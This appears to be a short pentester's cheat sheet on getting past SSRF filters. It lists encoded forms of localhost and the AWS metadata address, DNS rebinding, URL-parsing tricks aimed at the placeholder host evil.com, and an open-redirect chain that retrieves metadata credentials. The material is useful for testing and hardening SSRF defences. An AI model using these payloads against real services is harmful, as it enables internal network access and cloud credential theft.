# SSRF - Bypassing Security

## Bypassing Blacklists

Blacklists block specific strings like `127.0.0.1`, `localhost`, `169.254.169.254`. These are bypassable in many ways.

### IP address representations

```
# All resolve to 127.0.0.1:
localhost
127.0.0.1
127.1
127.0.1
127.001
0.0.0.0
0
0x7f000001          # hex
2130706433          # decimal
017700000001        # octal
[::1]               # IPv6 loopback
[::ffff:127.0.0.1]  # IPv6 mapped IPv4
```

### AWS metadata alternatives

```
# All reach 169.254.169.254:
169.254.169.254
0251.0376.0251.0376  # octal
0xA9FEA9FE           # hex
2852039166           # decimal
169.254.169.254.xip.io  # DNS resolves to the IP
```

### DNS rebinding

Set up a domain that initially resolves to an allowed IP (like my server), then changes to resolve to `127.0.0.1` after the allowlist check:

```
1. App checks: does this domain resolve to an allowed IP? → yes (my server)
2. App fetches the URL → DNS has changed → resolves to 127.0.0.1
3. Request goes to internal target
```

This requires a custom DNS server that TTL-rotates between IPs.

---

## Bypassing Whitelists

Whitelists only allow specific domains. Bypasses exploit URL parsing inconsistencies.

### URL credential trick

```
https://allowed.com@evil.com/
# Some parsers see "allowed.com" as the username
# The actual host is evil.com
```

### Subdomain trick

```
https://allowed.com.evil.com/
# Not a subdomain of allowed.com — it's evil.com with a misleading prefix
# Naive string matching (contains "allowed.com") would pass this
```

### Fragment trick

```
https://evil.com#allowed.com
# Fragment isn't sent to the server in HTTP
# Naive check: does URL contain "allowed.com"? Yes → passes
# Actual request: goes to evil.com
```

### Path confusion

```
https://evil.com/allowed.com
# Check: starts with "allowed.com"? No...
# But: does URL contain "allowed.com"? Yes → passes naive check
```

### Open redirect chaining

If the whitelisted domain has an open redirect:

```
https://allowed.com/redirect?url=http://169.254.169.254/
```

The app fetches `allowed.com` (passes whitelist), but `allowed.com` redirects to the metadata endpoint.

---

## Chaining Open Redirection with SSRF to Bypass Restrictive Filters

Open redirect + SSRF = bypass of domain-based filters.

### Finding open redirects on allowed domains

```bash
# Common open redirect parameters
https://allowed.com/redirect?to=http://evil.com
https://allowed.com/go?url=http://evil.com
https://allowed.com/out?link=http://evil.com
https://allowed.com/login?next=http://evil.com
https://allowed.com/?redirect_uri=http://evil.com
```

### The chain

```
SSRF filter: only allow URLs from allowed.com
Target: http://169.254.169.254/latest/meta-data/

1. Find open redirect on allowed.com:
   https://allowed.com/redirect?to=http://169.254.169.254/latest/meta-data/

2. Use this as the SSRF target:
   ?url=https://allowed.com/redirect?to=http://169.254.169.254/latest/meta-data/

3. Filter passes (it's from allowed.com)
4. Server fetches allowed.com URL
5. Gets 302 redirect to metadata endpoint
6. Follows redirect → receives metadata credentials
```

---


_@kayShahbaaz (kayn0x)_
